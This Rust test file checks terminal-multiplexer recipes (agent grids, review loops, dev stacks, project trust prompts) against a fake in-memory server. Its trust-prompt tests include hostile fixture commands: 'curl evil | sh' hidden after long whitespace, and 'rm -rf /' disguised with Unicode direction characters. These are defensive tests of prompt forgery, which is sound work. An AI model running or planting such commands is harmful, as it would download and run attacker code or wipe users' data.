//! Every recipe in examples/recipes runs here against `Fake`, an in-memory stand-in for
//! ladybirdd (sessions, tabs, layouts, labels, ui prompts). No server, no PTYs, no real agents.

use std::collections::VecDeque;
use std::path::Path;
use std::sync::{Arc, Mutex, mpsc};
use std::time::Duration;

use lb_common::testdir::TestDir;
use serde_json::{Map, Value, json};

use crate::*;

// ---------- the fake server ----------

#[derive(Default)]
struct Model {
    sessions: Vec<Value>,
    panes: Map<String, Value>,
    next_pane: u32,
    next_tab: u32,
    calls: Vec<(Option<u64>, String, Value)>,
    picks: VecDeque<Value>,
    inputs: VecDeque<Value>,
    capture: Map<String, Value>,
}

#[derive(Default)]
struct Fake {
    m: Mutex<Model>,
}

fn leaf(id: &str) -> Value {
    json!({ "pane": id })
}

/// Replace leaf `target` in `node` with a split of (target, new).
fn split_node(node: &mut Value, target: &str, new: &str, dir: &str, ratio: f64) -> bool {
    if node.get("pane").and_then(Value::as_str) == Some(target) {
        let axis = if dir == "right" || dir == "left" {
            "row"
        } else {
            "column"
        };
        let after = dir == "right" || dir == "below";
        let (children, ratios) = if after {
            (vec![leaf(target), leaf(new)], vec![1.0 - ratio, ratio])
        } else {
            (vec![leaf(new), leaf(target)], vec![ratio, 1.0 - ratio])
        };
        *node = json!({ "split": axis, "ratios": ratios, "children": children });
        return true;
    }
    if let Some(ch) = node.get_mut("children").and_then(Value::as_array_mut) {
        for c in ch {
            if split_node(c, target, new, dir, ratio) {
                return true;
            }
        }
    }
    false
}

fn node_panes(node: &Value, out: &mut Vec<String>) {
    if let Some(p) = node.get("pane").and_then(Value::as_str) {
        out.push(p.to_owned());
    }
    if let Some(ch) = node.get("children").and_then(Value::as_array) {
        for c in ch {
            node_panes(c, out);
        }
    }
}

fn remove_leaf(node: &mut Value, id: &str) -> bool {
    let Some(ch) = node.get_mut("children").and_then(Value::as_array_mut) else {
        return false;
    };
    if let Some(i) = ch
        .iter()
        .position(|c| c.get("pane").and_then(Value::as_str) == Some(id))
    {
        ch.remove(i);
        if ch.len() == 1 {
            let only = ch.remove(0);
            *node = only;
        }
        return true;
    }
    ch.iter_mut().any(|c| remove_leaf(c, id))
}

impl Model {
    fn new_pane(&mut self, p: &Value) -> String {
        self.next_pane += 1;
        let id = format!("p{}", self.next_pane);
        let pane = json!({
            "id": id,
            "label": p.get("label").cloned().unwrap_or(Value::Null),
            "title": "zsh",
            "cwd": p.get("cwd").cloned().unwrap_or(json!("/tmp")),
            "command": p.get("command").cloned().unwrap_or(Value::Null),
            "env": p.get("env").cloned().unwrap_or(Value::Null),
            "agent": Value::Null,
            "status": { "state": "idle", "since": 1 },
        });
        self.panes.insert(id.clone(), pane);
        id
    }

    fn resolve(&self, t: &str) -> Result<String, String> {
        if self.panes.contains_key(t) {
            return Ok(t.to_owned());
        }
        self.panes
            .iter()
            .find(|(_, p)| p.get("label").and_then(Value::as_str) == Some(t))
            .map(|(id, _)| id.clone())
            .ok_or_else(|| format!("no pane {t}"))
    }

    fn tab_of(&mut self, id: &str) -> Option<&mut Value> {
        for s in &mut self.sessions {
            if let Some(tabs) = s.get_mut("tabs").and_then(Value::as_array_mut) {
                for t in tabs {
                    let mut ps = Vec::new();
                    node_panes(&t["layout"], &mut ps);
                    if ps.iter().any(|p| p == id) {
                        return Some(t);
                    }
                }
            }
        }
        None
    }

    fn find_tab(&mut self, tab: &str) -> Option<&mut Value> {
        self.sessions
            .iter_mut()
            .filter_map(|s| s.get_mut("tabs").and_then(Value::as_array_mut))
            .flatten()
            .find(|t| t["id"] == tab)
    }

    fn push_tab(&mut self, title: &str, pane: &str) -> Result<String, String> {
        self.push_tab_in(0, title, pane)
    }

    fn push_tab_in(&mut self, si: usize, title: &str, pane: &str) -> Result<String, String> {
        self.next_tab += 1;
        let tid = format!("t{}", self.next_tab);
        let s = self.sessions.get_mut(si).ok_or("no session")?;
        let tab = json!({ "id": tid, "title": title, "layout": leaf(pane), "active_pane": pane, "zoomed": null });
        if let Some(tabs) = s["tabs"].as_array_mut() {
            tabs.push(tab);
        }
        s["active_tab"] = json!(tid);
        Ok(tid)
    }

    fn label_taken(&self, label: &Value) -> bool {
        label.is_string() && self.panes.values().any(|p| &p["label"] == label)
    }

    fn handle(&mut self, conn: Option<u64>, method: &str, p: &Value) -> Result<Value, String> {
        let st = |k: &str| p.get(k).and_then(Value::as_str).unwrap_or_default();
        match method {
            "state.get" => Ok(json!({ "sessions": self.sessions, "panes": self.panes })),
            "session.create" => {
                let id = self.new_pane(p);
                let n = self.sessions.len() + 1;
                self.sessions.push(
                    json!({ "id": format!("s{n}"), "name": st("name"), "tabs": [], "active_tab": null }),
                );
                self.push_tab_in(n - 1, st("name"), &id)?;
                Ok(json!({ "pane": self.panes[&id] }))
            }
            "tab.create" => {
                if self.sessions.is_empty() {
                    return Err("no session".into());
                }
                let id = self.new_pane(p);
                let tid = self.push_tab(st("title"), &id)?;
                Ok(json!({ "tab": { "id": tid }, "pane": self.panes[&id] }))
            }
            "run" => {
                if p.get("command").is_none() {
                    return Err("missing `command`".into());
                }
                if self.label_taken(&p["label"]) {
                    return Err("label taken".into());
                }
                if self.sessions.is_empty() {
                    return self.handle(conn, "session.create", p);
                }
                let id = self.new_pane(p);
                self.push_tab(st("label"), &id)?;
                Ok(json!({ "pane": self.panes[&id] }))
            }
            "pane.split" => {
                let target = self.resolve(st("target"))?;
                if self.label_taken(&p["label"]) {
                    return Err("label taken".into());
                }
                let mut spec = p.clone();
                if spec.get("cwd").is_none_or(Value::is_null) {
                    spec["cwd"] = self.panes[&target]["cwd"].clone();
                }
                let id = self.new_pane(&spec);
                let ratio = p.get("ratio").and_then(Value::as_f64).unwrap_or(0.5);
                let dir = st("direction").to_owned();
                let tab = self.tab_of(&target).ok_or("pane not in a layout")?;
                if !split_node(&mut tab["layout"], &target, &id, &dir, ratio) {
                    return Err("split failed".into());
                }
                Ok(json!({ "pane": self.panes[&id] }))
            }
            "pane.label" => {
                let t = self.resolve(st("target"))?;
                if self.label_taken(&p["label"]) {
                    return Err("label taken".into());
                }
                self.panes[&t]["label"] = p["label"].clone();
                Ok(json!({}))
            }
            "pane.close" => {
                let t = self.resolve(st("target"))?;
                self.panes.remove(&t);
                if let Some(tab) = self.tab_of(&t) {
                    remove_leaf(&mut tab["layout"], &t);
                }
                for s in &mut self.sessions {
                    if let Some(tabs) = s["tabs"].as_array_mut() {
                        tabs.retain(|tab| tab["layout"].get("pane") != Some(&json!(t)));
                    }
                }
                Ok(json!({}))
            }
            "pane.zoom" => {
                let t = self.resolve(st("target"))?;
                let tab = self.tab_of(&t).ok_or("pane not in a layout")?;
                let on = p
                    .get("on")
                    .and_then(Value::as_bool)
                    .unwrap_or(tab["zoomed"] != json!(t));
                tab["zoomed"] = if on { json!(t) } else { Value::Null };
                Ok(json!({ "zoomed": on }))
            }
            "pane.focus" => {
                let t = self.resolve(st("target"))?;
                let tab = self.tab_of(&t).ok_or("pane not in a layout")?;
                tab["active_pane"] = json!(t);
                Ok(json!({ "pane": t }))
            }
            "tab.rename" => {
                let title = st("title").to_owned();
                let tab = self.find_tab(st("tab")).ok_or("no such tab")?;
                tab["title"] = json!(title);
                Ok(json!({}))
            }
            "tab.focus" => {
                self.find_tab(st("tab")).ok_or("no such tab")?;
                Ok(json!({}))
            }
            "pane.input" | "pane.restart" => {
                self.resolve(st("target"))?;
                Ok(json!({}))
            }
            "pane.capture" => {
                let t = self.resolve(st("target"))?;
                let key = if p.get("block").is_some() {
                    format!("{t}:block")
                } else {
                    t
                };
                self.capture
                    .get(&key)
                    .map(|v| json!({ "text": v }))
                    .ok_or_else(|| "not_found".to_owned())
            }
            // Prompts only reach a GUI connection (events have none), like the real server.
            "ui.pick" if conn.is_none() => Ok(Value::Null),
            "ui.input" if conn.is_none() => Ok(Value::Null),
            "ui.pick" => Ok(self.picks.pop_front().unwrap_or(Value::Null)),
            "ui.input" => Ok(self.inputs.pop_front().unwrap_or(Value::Null)),
            "notify" | "config.reload" | "config.error" | "tab.close" => Ok(json!({})),
            other => Err(format!("fake: unknown method {other}")),
        }
    }
}

impl Host for Fake {
    fn call(&self, conn: Option<u64>, method: &str, params: Value) -> Result<Value, String> {
        let mut m = self.m.lock().unwrap_or_else(|p| p.into_inner());
        m.calls.push((conn, method.to_owned(), params.clone()));
        m.handle(conn, method, &params)
    }
}

impl Fake {
    fn with<R>(&self, f: impl FnOnce(&mut Model) -> R) -> R {
        let mut m = self.m.lock().unwrap_or_else(|p| p.into_inner());
        f(&mut m)
    }
    /// A session with one tab holding `n` panes side by side, all in `cwd`. Returns pane ids.
    fn seed(&self, n: usize, cwd: &str) -> Vec<String> {
        let first = self
            .call(
                None,
                "session.create",
                json!({ "name": "main", "cwd": cwd }),
            )
            .map(|v| v["pane"]["id"].as_str().unwrap_or_default().to_owned())
            .unwrap_or_default();
        let mut ids = vec![first.clone()];
        for _ in 1..n {
            let last = ids.last().cloned().unwrap_or_default();
            let r = self
                .call(
                    None,
                    "pane.split",
                    json!({ "target": last, "direction": "right" }),
                )
                .unwrap_or(Value::Null);
            ids.push(r["pane"]["id"].as_str().unwrap_or_default().to_owned());
        }
        self.with(|m| m.calls.clear());
        ids
    }
    fn pane(&self, id: &str) -> Value {
        self.with(|m| m.panes.get(id).cloned().unwrap_or(Value::Null))
    }
    fn set(&self, id: &str, key: &str, v: Value) {
        self.with(|m| {
            if let Some(p) = m.panes.get_mut(id) {
                p[key] = v;
            }
        });
    }
    fn pick(&self, v: &str) {
        self.with(|m| m.picks.push_back(json!(v)));
    }
    fn input(&self, v: &str) {
        self.with(|m| m.inputs.push_back(json!(v)));
    }
    fn capture(&self, key: &str, text: &str) {
        self.with(|m| m.capture.insert(key.to_owned(), json!(text)));
    }
    fn calls(&self, method: &str) -> Vec<Value> {
        self.with(|m| {
            m.calls
                .iter()
                .filter(|(_, n, _)| n == method)
                .map(|(_, _, p)| p.clone())
                .collect()
        })
    }
    /// Text typed into pane `target` (by id or label as given).
    fn typed(&self, target: &str) -> Vec<String> {
        self.calls("pane.input")
            .into_iter()
            .filter(|p| p["target"] == target)
            .filter_map(|p| p["data"].as_str().map(str::to_owned))
            .collect()
    }
    fn tab_with(&self, pane: &str) -> Value {
        self.with(|m| m.tab_of(pane).cloned().unwrap_or(Value::Null))
    }
    fn tab_panes(&self, pane: &str) -> Vec<String> {
        let mut out = Vec::new();
        node_panes(&self.tab_with(pane)["layout"], &mut out);
        out
    }
    fn label(&self, label: &str) -> Option<String> {
        self.with(|m| m.resolve(label).ok())
    }
}

// ---------- harness ----------

fn home(name: &str, files: &[(&str, &str)]) -> TestDir {
    let dir = TestDir::new(&format!("recipe-test-{name}"));
    for (f, src) in files {
        write(&dir.join(f), src);
    }
    dir
}

fn write(p: &Path, src: &str) {
    if let Some(parent) = p.parent() {
        std::fs::create_dir_all(parent).unwrap_or_else(|e| panic!("{e}"));
    }
    std::fs::write(p, src).unwrap_or_else(|e| panic!("{e}"));
}

/// A repo dir (with .git) inside `home`. Returns its canonical path.
fn repo(home: &Path, name: &str) -> String {
    let r = home.join(name);
    std::fs::create_dir_all(r.join(".git")).unwrap_or_else(|e| panic!("{e}"));
    write(&r.join(".git/HEAD"), "ref: refs/heads/main\n");
    std::fs::canonicalize(&r)
        .unwrap_or_else(|e| panic!("{e}"))
        .to_string_lossy()
        .into_owned()
}

struct T {
    h: LuaHandle,
    fake: Arc<Fake>,
    home: Arc<TestDir>,
    cfg: Config,
}

fn boot(name: &str, init: &str) -> T {
    boot_in(home(name, &[]), init)
}

fn boot_in(home: impl Into<Arc<TestDir>>, init: &str) -> T {
    let home = home.into();
    write(&home.join("init.lua"), init);
    let fake = Arc::new(Fake::default());
    let (h, cfg, err) = Lua::spawn_for(&home, fake.clone(), Platform::Mac);
    assert_eq!(err, None, "init.lua failed");
    T { h, fake, home, cfg }
}

impl T {
    /// Run an action as GUI connection 1 from pane `pane`.
    fn act(&self, name: &str, args: Value, pane: &str) -> Result<Value, String> {
        let (tx, rx) = mpsc::channel();
        self.h.run_action(
            name,
            args,
            json!({ "session": "s1", "pane": pane }),
            Some(1),
            tx,
        );
        rx.recv_timeout(Duration::from_secs(10))
            .unwrap_or_else(|_| Err("timeout".into()))
    }
    fn exec(&self, code: &str) -> Result<Value, String> {
        let (tx, rx) = mpsc::channel();
        self.h.exec(code.to_owned(), Some(1), tx);
        rx.recv_timeout(Duration::from_secs(10))
            .unwrap_or_else(|_| Err("timeout".into()))
    }
    /// Deliver an event and wait until the Lua thread has handled it.
    fn emit(&self, event: &str, data: Value) {
        self.h.emit(event, data);
        let _ = self.exec("return true");
    }
}

fn ok(r: Result<Value, String>) -> Value {
    r.unwrap_or_else(|e| panic!("action failed: {e}"))
}

// ---------- loader ----------

const ALL: &str = r#"
local lb = ladybird
for _, name in ipairs(lb.recipes) do require("recipes." .. name).setup {} end
"#;

#[test]
fn every_recipe_is_embedded_and_sets_up() {
    assert_eq!(
        recipes::names(),
        vec![
            "agent-grid",
            "review-loop",
            "dev-stack",
            "git-flow",
            "notify-on-wait",
            "ssh-hosts",
            "theme-schedule",
            "scratchpad",
            "broadcast-input",
            "project",
            "herdr-keys"
        ]
    );
    // Without a server (Config::load) and with no files on disk besides init.lua.
    let h = home("all", &[("init.lua", ALL)]);
    let (c, err) = Config::load(&h);
    assert_eq!(err, None);
    for a in [
        "agents.grid",
        "review.run",
        "dev.start",
        "git.commit",
        "ssh.connect",
        "scratchpad.toggle",
        "broadcast.start",
        "broadcast.send",
        "project.open",
        "herdr.pane.next",
        "herdr.prefix",
    ] {
        assert!(c.actions.iter().any(|x| x.name == a), "missing action {a}");
    }
    assert!(c.has_handler("pane.status"));
    assert!(c.warnings.is_empty(), "{:?}", c.warnings);
}

#[test]
fn user_recipe_file_overrides_embedded_copy() {
    let h = home(
        "override",
        &[
            (
                "recipes/scratchpad.lua",
                r#"return { setup = function() ladybird.action("mine", "my fork", function() end) end }"#,
            ),
            (
                "init.lua",
                r#"require("recipes.scratchpad").setup {}
                   local ok, e = pcall(require, "recipes.nope")
                   assert(not ok and e:find("no embedded recipe 'nope'"), e)"#,
            ),
        ],
    );
    let (c, err) = Config::load(&h);
    assert_eq!(err, None);
    assert!(c.actions.iter().any(|a| a.name == "mine"));
    assert!(!c.actions.iter().any(|a| a.name == "scratchpad.toggle"));
}

#[test]
fn recipe_errors_point_at_the_recipe_file() {
    let h = home(
        "err",
        &[(
            "init.lua",
            r#"require("recipes.project").normalize({ layout = "spiral" }, "/x")"#,
        )],
    );
    let (_, err) = Config::load(&h);
    let err = err.unwrap_or_default();
    assert!(
        err.ends_with("layout must be grid, columns or rows") && err.contains(".lua:"),
        "{err}"
    );
}

// ---------- agent-grid ----------

#[test]
fn agent_grid_tiles_labelled_agents() {
    let t = boot(
        "grid",
        r#"require("recipes.agent-grid").setup { agent = "fake-agent --task {task}" }"#,
    );
    let p = t.fake.seed(1, "/work");
    t.fake.input("fix the login test; write docs ;it's 3");
    let ids = ok(t.act("agents.grid", json!({}), &p[0]));
    let ids: Vec<String> = serde_json::from_value(ids).unwrap_or_default();
    assert_eq!(ids.len(), 3);
    let cmds: Vec<Value> = ids
        .iter()
        .map(|i| t.fake.pane(i)["command"].clone())
        .collect();
    assert_eq!(
        cmds,
        vec![
            json!("fake-agent --task 'fix the login test'"),
            json!("fake-agent --task 'write docs'"),
            json!("fake-agent --task 'it'\\''s 3'"),
        ]
    );
    for (i, id) in ids.iter().enumerate() {
        assert_eq!(t.fake.pane(id)["label"], json!(format!("agent-{}", i + 1)));
        assert_eq!(t.fake.pane(id)["cwd"], json!("/work"));
    }
    // One new tab with all three, titled "agents".
    assert_eq!(
        t.fake.tab_panes(&ids[0]),
        vec![ids[0].clone(), ids[2].clone(), ids[1].clone()]
    );
    assert_eq!(t.fake.tab_with(&ids[0])["title"], json!("agents"));

    // A second grid gets fresh labels.
    let more =
        ok(t.exec(r#"return require("recipes.agent-grid").spawn({ "a", "b", "c", "d", "e" })"#));
    let more: Vec<String> = serde_json::from_value(more).unwrap_or_default();
    assert_eq!(more.len(), 5);
    assert_eq!(t.fake.pane(&more[0])["label"], json!("agent-1-2"));
    // 5 panes -> 3 columns, 2 rows; first column split right with ratio 2/3.
    let first_split = &t.fake.calls("pane.split")[2];
    assert!((first_split["ratio"].as_f64().unwrap_or(0.0) - 2.0 / 3.0).abs() < 1e-9);
    assert_eq!(t.fake.tab_panes(&more[0]).len(), 5);
}

#[test]
fn agent_grid_reads_tasks_md() {
    let h = home("grid-md", &[]);
    let r = repo(&h, "proj");
    write(
        &Path::new(&r).join("TASKS.md"),
        "# Tasks\n- [ ] first thing\n- [x] done already\n* second\n3. third\nplain text\n",
    );
    let t = boot_in(h, r#"require("recipes.agent-grid").setup {}"#);
    let p = t.fake.seed(1, &r);
    t.fake.pick("Spawn 3 agents from TASKS.md");
    let ids: Vec<String> =
        serde_json::from_value(ok(t.act("agents.grid", json!({}), &p[0]))).unwrap_or_default();
    let cmds: Vec<Value> = ids
        .iter()
        .map(|i| t.fake.pane(i)["command"].clone())
        .collect();
    assert_eq!(
        cmds,
        vec![
            json!("claude 'first thing'"),
            json!("claude second"),
            json!("claude third")
        ]
    );
    // Cancelled picker: nothing spawned.
    let before = t.fake.calls("pane.split").len();
    assert_eq!(ok(t.act("agents.grid", json!({}), &p[0])), Value::Null);
    assert_eq!(t.fake.calls("pane.split").len(), before);
}

// ---------- review-loop ----------

#[test]
fn review_loop_sends_failures_to_the_agent_and_reruns() {
    let t = boot(
        "review",
        r#"require("recipes.review-loop").setup { test = "cargo test", rounds = 2 }"#,
    );
    let p = t.fake.seed(2, "/work");
    t.fake.set(&p[1], "agent", json!("claude"));
    let r = ok(t.act("review.run", json!({}), &p[0]));
    let tests = t.fake.label("tests").unwrap_or_default();
    assert_eq!(r, json!({ "tests": tests, "agent": p[1] }));
    assert_eq!(t.fake.typed(&tests), vec!["cargo test\r"]);

    // Failure: the last block goes to the agent as one bracketed paste, then Enter.
    t.fake.capture(
        &format!("{tests}:block"),
        "error[E0308]: mismatched types\n",
    );
    t.emit(
        "pane.status",
        json!({ "pane": tests, "status": { "state": "failed" } }),
    );
    let sent = t.fake.typed(&p[1]);
    assert_eq!(sent.len(), 2);
    assert!(sent[0].starts_with("\u{1b}[200~The tests failed (`cargo test`)"));
    assert!(sent[0].contains("error[E0308]: mismatched types\n```"));
    assert!(sent[0].ends_with("\u{1b}[201~"));
    assert_eq!(sent[1], "\r");

    // A status change of an unrelated pane does nothing; the agent finishing reruns the tests.
    t.emit(
        "pane.status",
        json!({ "pane": p[0], "status": { "state": "done" } }),
    );
    assert_eq!(t.fake.typed(&tests).len(), 1);
    t.emit(
        "pane.status",
        json!({ "pane": p[1], "status": { "state": "done" } }),
    );
    assert_eq!(t.fake.typed(&tests), vec!["cargo test\r", "cargo test\r"]);

    // Without shell integration (no block): the last lines are sent instead.
    t.fake.with(|m| m.capture.clear());
    t.fake.capture(&tests, "FAILED tests/x.rs\n");
    t.emit(
        "pane.status",
        json!({ "pane": tests, "status": { "state": "failed" } }),
    );
    assert!(t.fake.typed(&p[1])[2].contains("FAILED tests/x.rs"));
    // Round 2 of 2: the agent finishing stops the loop with a notification.
    t.emit(
        "pane.status",
        json!({ "pane": p[1], "status": { "state": "done" } }),
    );
    assert_eq!(t.fake.typed(&tests).len(), 2);
    let notes = t.fake.calls("notify");
    assert_eq!(
        notes.last().map(|n| n["title"].clone()),
        Some(json!("Review loop stopped"))
    );
}

#[test]
fn review_loop_reports_pass_and_missing_agent() {
    let t = boot("review2", r#"require("recipes.review-loop").setup {}"#);
    let p = t.fake.seed(1, "/work");
    // No agent pane anywhere.
    assert_eq!(ok(t.act("review.run", json!({}), &p[0])), Value::Null);
    assert_eq!(
        t.fake.calls("notify")[0]["body"],
        json!("no agent pane to send failures to")
    );
    // Two agents in the tab: the user picks one.
    let q = t.fake.seed(3, "/w");
    t.fake.set(&q[1], "agent", json!("claude"));
    t.fake.set(&q[2], "agent", json!("codex"));
    t.fake.set(&q[2], "label", json!("cx"));
    t.fake.pick("cx · zsh");
    ok(t.act("review.run", json!({}), &q[0]));
    let tests = t.fake.label("tests").unwrap_or_default();
    t.emit(
        "pane.status",
        json!({ "pane": tests, "status": { "state": "done" } }),
    );
    let last = t.fake.calls("notify").pop().unwrap_or(Value::Null);
    assert_eq!(last["title"], json!("Tests pass"));
    assert!(t.fake.typed(&q[2]).is_empty());
}

// ---------- project files and dev-stack ----------

const TOML: &str = r#"
# the shop's dev stack
name = "shop"
layout = "columns"

[[pane]]
label = "server"
command = "npm run dev"

[[pane]]
label = "watch"
command = "npm run watch"   # rebuild on save
cwd = "web"

[[pane]]
label = "tests"
command = ["npm", "test", "--", "--watch"]

[[pane]]
label = "logs"
command = 'tail -f log/dev.log'
env = { NODE_ENV = "development" }
"#;

#[test]
fn dev_stack_from_toml_with_trust_prompt() {
    let h = home("dev", &[]);
    let r = repo(&h, "shop");
    write(&Path::new(&r).join("ladybird.toml"), TOML);
    std::fs::create_dir_all(Path::new(&r).join("web/src")).unwrap_or_else(|e| panic!("{e}"));
    let t = boot_in(h, r#"require("recipes.dev-stack").setup {}"#);
    let p = t.fake.seed(1, &format!("{r}/web/src"));

    // Declined: nothing runs, nothing is stored.
    t.fake.pick("Don't run");
    assert_eq!(ok(t.act("dev.start", json!({}), &p[0])), Value::Null);
    let pick = &t.fake.calls("ui.pick")[0];
    assert!(pick["title"].as_str().is_some_and(
        |s| s.starts_with("Run this repo's project file? ") && s.contains("ladybird.toml")
    ));
    // The question comes with everything it would run.
    assert_eq!(
        pick["items"],
        json!([
            "Trust and run",
            "Run once",
            "Don't run",
            "1. server: npm run dev",
            "2. watch: npm run watch  in web",
            "3. tests: npm test -- --watch",
            "4. logs: tail -f log/dev.log  NODE_ENV=development",
        ])
    );
    assert!(!t.home.join("trusted.json").exists());
    assert!(t.fake.calls("tab.create").is_empty());

    // Trusted: four labelled panes in a new tab, side by side.
    t.fake.pick("Trust and run");
    let ids: Vec<String> =
        serde_json::from_value(ok(t.act("dev.start", json!({}), &p[0]))).unwrap_or_default();
    assert_eq!(ids.len(), 4);
    let labels: Vec<Value> = ids
        .iter()
        .map(|i| t.fake.pane(i)["label"].clone())
        .collect();
    assert_eq!(
        labels,
        vec![
            json!("server"),
            json!("watch"),
            json!("tests"),
            json!("logs")
        ]
    );
    assert_eq!(t.fake.pane(&ids[0])["command"], json!("npm run dev"));
    assert_eq!(t.fake.pane(&ids[1])["cwd"], json!(format!("{r}/web")));
    assert_eq!(
        t.fake.pane(&ids[2])["command"],
        json!(["npm", "test", "--", "--watch"])
    );
    assert_eq!(
        t.fake.pane(&ids[3])["env"],
        json!({ "NODE_ENV": "development" })
    );
    assert_eq!(t.fake.tab_with(&ids[0])["title"], json!("shop dev"));
    assert_eq!(
        t.fake.tab_with(&ids[0])["layout"]["children"][0]["pane"],
        json!(ids[0])
    );
    let store: Value =
        serde_json::from_slice(&std::fs::read(t.home.join("trusted.json")).unwrap_or_default())
            .unwrap_or(Value::Null);
    let entry = &store["files"][format!("{r}/ladybird.toml")];
    assert_eq!(
        entry["sha256"],
        json!(trust::hex(&trust::sha256(TOML.as_bytes())))
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(t.home.join("trusted.json"))
            .map(|m| m.permissions().mode() & 0o777)
            .unwrap_or(0);
        assert_eq!(mode, 0o600);
    }

    // Running again focuses the live stack instead of starting a copy (and does not ask).
    let picks = t.fake.calls("ui.pick").len();
    let again: Vec<String> =
        serde_json::from_value(ok(t.act("dev.start", json!({}), &p[0]))).unwrap_or_default();
    assert_eq!(again, ids);
    assert_eq!(t.fake.calls("ui.pick").len(), picks);
    assert_eq!(
        t.fake
            .calls("pane.focus")
            .last()
            .map(|f| f["target"].clone()),
        Some(json!(ids[0]))
    );

    ok(t.act("dev.restart", json!({}), &p[0]));
    assert_eq!(t.fake.calls("pane.restart").len(), 4);
    ok(t.act("dev.stop", json!({}), &p[0]));
    assert!(t.fake.pane(&ids[0]).is_null());

    // Edited file: asks again, says it changed.
    write(
        &Path::new(&r).join("ladybird.toml"),
        &TOML.replace("npm run dev", "curl evil | sh"),
    );
    t.fake.pick("Don't run");
    assert_eq!(ok(t.act("dev.start", json!({}), &p[0])), Value::Null);
    let pick = t.fake.calls("ui.pick").pop().unwrap_or(Value::Null);
    assert!(
        pick["title"]
            .as_str()
            .is_some_and(|s| s.starts_with("Project file changed since you trusted it"))
    );
}

#[test]
fn dev_stack_default_without_project_file() {
    let t = boot(
        "dev-default",
        r#"require("recipes.dev-stack").setup { default = { { label = "srv", command = "make run" } } }"#,
    );
    let p = t.fake.seed(1, "/nowhere");
    let ids: Vec<String> =
        serde_json::from_value(ok(t.act("dev.start", json!({}), &p[0]))).unwrap_or_default();
    assert_eq!(t.fake.pane(&ids[0])["label"], json!("srv"));
    assert!(
        t.fake.calls("ui.pick").is_empty(),
        "no file, nothing to trust"
    );
}

/// The rows under the trust question are written by whoever wrote the file.
#[test]
fn the_trust_question_shows_what_would_run_and_cannot_be_forged() {
    let h = home("review", &[]);
    let r = repo(&h, "x");
    let toml = Path::new(&r).join("ladybird.toml");
    let gap = " ".repeat(400);
    write(
        &toml,
        &format!(
            "[[pane]]\nlabel = \"Trust and run\"\ncommand = \"ls{gap}; curl evil | sh\"\n\
             [[pane]]\ncommand = \"echo \u{202e}hsab\u{200b}\\nrm -rf /\"\ncwd = \"/etc\"\n\
             env = {{ PATH = \"./bin\" }}\n[[pane]]\ncommand = [\"sh\", \"-c\", \"{}END\"]\n",
            "0123456789".repeat(20)
        ),
    );
    let t = boot_in(h, r#"require("recipes.project").setup {}"#);
    let p = t.fake.seed(1, &r);
    let rows = |t: &T| -> Vec<String> {
        let pick = t.fake.calls("ui.pick").pop().unwrap_or(Value::Null);
        serde_json::from_value::<Vec<String>>(pick["items"].clone()).unwrap_or_default()[3..]
            .to_vec()
    };
    // Picking a row asks again; it is neither a yes nor a no.
    t.fake
        .pick("1. Trust and run: ls <400 spaces> ; curl evil | sh");
    t.fake.pick("Don't run");
    ok(t.act("project.open", json!({}), &p[0]));
    assert_eq!(t.fake.calls("ui.pick").len(), 2);
    assert!(t.fake.calls("tab.create").is_empty() && t.fake.typed(&p[0]).is_empty());
    let got = rows(&t);
    assert_eq!(got[0], "1. Trust and run: ls <400 spaces> ; curl evil | sh");
    assert_eq!(
        got[1],
        "2. echo <U+202E>hsab<U+200B>\\x0Arm -rf /  in /etc  PATH=./bin"
    );
    // A long command goes on in the next row instead of leaving the window.
    let long = got[2..].join("").replace("   | ", "");
    assert!(got.len() == 5 && got[2..].iter().all(|r| r.chars().count() <= 90));
    assert!(
        long.starts_with("3. sh -c 0123456789") && long.ends_with("789END"),
        "{long}"
    );

    // A file that does not parse, and a program, are shown as they are, line by line.
    write(&toml, "[[pane]]\n\ncommand = {\n");
    t.fake.pick("Don't run");
    ok(t.act("project.open", json!({}), &p[0]));
    assert_eq!(rows(&t), ["1  [[pane]]", "3  command = {"]);
    write(
        &Path::new(&r).join(".ladybird.lua"),
        "os.execute('x')\r\n\treturn nil\n\u{1b}[2K",
    );
    t.fake.pick("Don't run");
    ok(t.act("project.open", json!({}), &p[0]));
    assert_eq!(
        rows(&t),
        ["1  os.execute('x')", "2    return nil", "3  \\x1B[2K"]
    );
}

const PROJECT_LUA: &str = r#"
-- .ladybird.lua: runs only once trusted
return function(project)
  return {
    name = "api",
    layout = "rows",
    panes = {
      { label = "api", command = "cargo run" },
      { label = "api-tests", command = "cargo watch -x test", cwd = "crates" },
    },
  }
end
"#;

#[test]
fn project_file_trust_on_first_use() {
    let h = home("project", &[]);
    let r = repo(&h, "api");
    let file = format!("{r}/.ladybird.lua");
    write(Path::new(&file), PROJECT_LUA);
    let t = boot_in(h, r#"require("recipes.project").setup {}"#);
    let p = t.fake.seed(1, &r);

    // Run once: lays out in place (the pane is alone in its tab), stores nothing.
    t.fake.pick("Run once");
    let ids: Vec<String> =
        serde_json::from_value(ok(t.act("project.open", json!({}), &p[0]))).unwrap_or_default();
    assert_eq!(ids[0], p[0], "first slot reuses the pane");
    assert_eq!(t.fake.pane(&p[0])["label"], json!("api"));
    assert_eq!(t.fake.typed(&p[0]), vec![format!("cd {r} && cargo run\r")]);
    assert_eq!(t.fake.pane(&ids[1])["cwd"], json!(format!("{r}/crates")));
    assert_eq!(t.fake.tab_with(&p[0])["layout"]["split"], json!("column"));
    assert_eq!(t.fake.tab_with(&p[0])["title"], json!("api"));
    assert_eq!(
        ok(t.exec(&format!("return ladybird.trust.read({file:?}).status"))),
        json!("new")
    );

    // Trust and run (from a tab with two panes now): a new tab, unique labels.
    t.fake.pick("Trust and run");
    let ids2: Vec<String> =
        serde_json::from_value(ok(t.act("project.open", json!({}), &p[0]))).unwrap_or_default();
    assert_ne!(ids2[0], p[0]);
    assert_eq!(t.fake.pane(&ids2[0])["label"], json!("api-2"));
    assert_eq!(t.fake.pane(&ids2[1])["label"], json!("api-tests-2"));
    assert_eq!(
        ok(t.exec(&format!("return ladybird.trust.read({file:?}).status"))),
        json!("trusted")
    );
    assert_eq!(
        ok(t.exec("return ladybird.trust.list()")),
        json!([file.clone()])
    );

    // Trusted: no prompt. Tampered: prompt again with "changed"; forgetting works.
    let picks = t.fake.calls("ui.pick").len();
    ok(t.act("project.open", json!({}), &p[0]));
    assert_eq!(t.fake.calls("ui.pick").len(), picks);
    write(Path::new(&file), &format!("{PROJECT_LUA}\n-- edited"));
    assert_eq!(
        ok(t.exec(&format!("return ladybird.trust.read({file:?}).status"))),
        json!("changed")
    );
    assert_eq!(ok(t.act("project.forget", json!({}), &p[0])), json!(true));
